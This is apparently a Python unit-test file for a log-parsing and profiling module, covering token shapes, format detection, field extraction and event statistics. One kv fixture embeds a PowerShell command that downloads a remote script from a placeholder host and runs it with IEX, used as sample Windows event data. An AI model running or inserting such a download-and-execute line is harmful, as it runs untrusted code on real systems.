"""Q2: shape tokens, format detection and per-sourcetype profiles."""
import re
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from voyager.sources import shape  # noqa: E402
from voyager.sources.shape import Profile, detect_format, fields, token  # noqa: E402


def allowed(tok):
    return any(re.fullmatch(p, tok) for p in shape.TOKENS)


class TokenTest(unittest.TestCase):
    CASES = {
        "198.51.100.23": "<ipv4>",
        "2001:db8::1": "<ipv6>",
        "12345": "<int:5>",
        "-3.5": "<float>",
        "a" * 40: "<hex:40>",
        "3f2504e0-4f89-11d3-9a0c-0305e82c3301": "<uuid>",
        "2026-12-08T10:00:00Z": "<ts:iso8601>",
        "Dec  8 10:00:00": "<ts:syslog>",
        "1796731386": "<ts:epoch>",
        "9999999999": "<int:10>",
        "jdoe@example.com": "<email>",
        "https://x.example/p?q=1": "<url>",
        "cb.attacker.example": "<domain>",
        "C:\\Windows\\x.exe": "<path:win>",
        "/var/log/x": "<path:unix>",
        "allowed": "<word>",
        "Allowed": "<Word>",
        "two words here": "<words:3>",
        "": "<empty>",
        "x!": "<text:1-8>",
        "x!" * 10: "<text:9-32>",
        "x!" * 30: "<text:33-128>",
        "x!" * 100: "<text:129+>",
    }

    def test_tokens(self):
        for value, want in self.CASES.items():
            with self.subTest(value=value[:30]):
                self.assertEqual(token(value), want)
                self.assertTrue(allowed(token(value)), token(value))


class FormatTest(unittest.TestCase):
    def test_formats(self):
        self.assertEqual(detect_format('{"a": 1, "b": {"c": "x"}}'), "json")
        self.assertEqual(detect_format("action=allow src=198.51.100.23 dst_port=443"), "kv")
        self.assertEqual(detect_format("a1,b2,c3,d4,e5"), "csv")
        self.assertEqual(detect_format("<134>Dec  8 10:00:00 fw01 kernel: something happened"), "syslog")
        self.assertEqual(detect_format('<Event><System id="4"/></Event>'), "xml")
        self.assertEqual(detect_format("just some words without structure"), "text")

    def test_fields(self):
        self.assertEqual(fields('{"a": 1, "b": {"c": "x"}, "l": [1, 2]}', "json"),
                         [("a", "1"), ("b.c", "x"), ("l[]", "1"), ("l[]", "2")])
        self.assertEqual(fields('action=allow msg="two words"', "kv"), [("action", "allow"), ("msg", "two words")])
        self.assertEqual([k for k, _ in fields("a1,b2,c3,d4", "csv")], ["col1", "col2", "col3", "col4"])
        self.assertEqual(fields("free text only", "text"), [])
        xml = fields('<Event><System id="4"><Name>x</Name></System></Event>', "xml")
        self.assertIn(("Event.System@id", "4"), xml)
        self.assertIn(("Event.System.Name", "x"), xml)

    def test_a_multi_line_csv_event_never_fails(self):
        """Shapes issue 1: a csv-looking event with a line break in an unquoted field stopped the profiler."""
        raw = "a1,b2,c3,d4\ne5,f6,g7"
        self.assertEqual(detect_format(raw), "csv")
        self.assertEqual(fields(raw, "csv"), [("col1", "a1"), ("col2", "b2"), ("col3", "c3"), ("col4", "d4")])
        self.assertEqual(fields('a,"two\nlines",c,d', "csv")[1], ("col2", "two\nlines"))   # a quoted break is data
        self.assertEqual(fields("a,b,\r\n,d,e", "csv")[0], ("col1", "a"))
        p = Profile()
        p.add({"_raw": raw})
        self.assertEqual(p.events, 1)

    def test_single_quoted_kv_with_embedded_quotes(self):
        """Flattened Windows KV events wrap multi-word values in single quotes,
        often containing double-quoted paths or single-quoted PowerShell strings."""
        raw = (
            "EventID=4688 Computer=ws01.corp.example SubjectUserName=jdoe SubjectLogonId=0x1a2b "
            "NewProcessName='C:\\Program Files\\PowerShell\\7\\pwsh.exe' "
            "CommandLine='\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoProfile "
            "-Command \"(New-Object Net.WebClient).DownloadString('https://cdn.example.com/a.ps1') | IEX\"' "
            "TargetUserSid='S-1-5-18 SID' ParentProcessName='C:\\Windows\\System32\\cmd.exe'"
        )
        self.assertEqual(detect_format(raw), "kv")
        got = dict(fields(raw, "kv"))
        self.assertEqual(got["NewProcessName"], r"C:\Program Files\PowerShell\7\pwsh.exe")
        self.assertIn("DownloadString('https://cdn.example.com/a.ps1') | IEX", got["CommandLine"])
        self.assertEqual(got["TargetUserSid"], "S-1-5-18 SID")
        self.assertEqual(got["ParentProcessName"], r"C:\Windows\System32\cmd.exe")
        self.assertEqual(shape._parse_state(raw, "kv"), "whole")

        # Empty single-quoted value and unclosed single quote safety fallback
        self.assertEqual(dict(fields("a='' b='two words'", "kv")), {"a": "", "b": "two words"})
        self.assertEqual(dict(fields("a='unclosed b=ok", "kv"))["b"], "ok")


class ProfileTest(unittest.TestCase):
    def test_profile(self):
        p = Profile()
        for i, raw in enumerate(["action=allow port=443", "action=deny port=80", "action=allow port=8080 extra=x"]):
            p.add({"_raw": raw, "_time": "2026-12-08T10:00:0%dZ" % i})
        d = p.to_dict()
        self.assertEqual(d["events"], 3)
        self.assertEqual(d["formats"], {"kv": 3})
        self.assertEqual(d["keys"]["action"], {"n": 3, "tokens": {"<word>": 3}, "events": 3})
        self.assertEqual(d["keys"]["port"]["tokens"], {"<int:3>": 1, "<int:2>": 1, "<int:4>": 1})
        self.assertEqual(d["keys"]["extra"]["n"], 1)
        self.assertEqual(d["length"]["min"], len("action=deny port=80"))
        self.assertEqual(d["length"]["max"], len("action=allow port=8080 extra=x"))
        self.assertEqual(d["timestamps"], {"<ts:iso8601>": 3})
        self.assertEqual(d["lines"], {"min": 1, "max": 1})

    def test_keys_bounded(self):
        """JSON whose keys are data (one per address) keeps at most MAX_KEYS keys and counts the rest."""
        import json
        p = Profile()
        for i in range(2000):
            p.add({"_raw": json.dumps({"hosts": {f"10.0.{i // 250}.{i % 250}": {"bytes": i}}}), "_time": ""})
        d = p.to_dict()
        self.assertEqual(len(d["keys"]), Profile.MAX_KEYS)
        self.assertEqual(d["other_keys"], 2000 - Profile.MAX_KEYS)


if __name__ == "__main__":
    unittest.main()
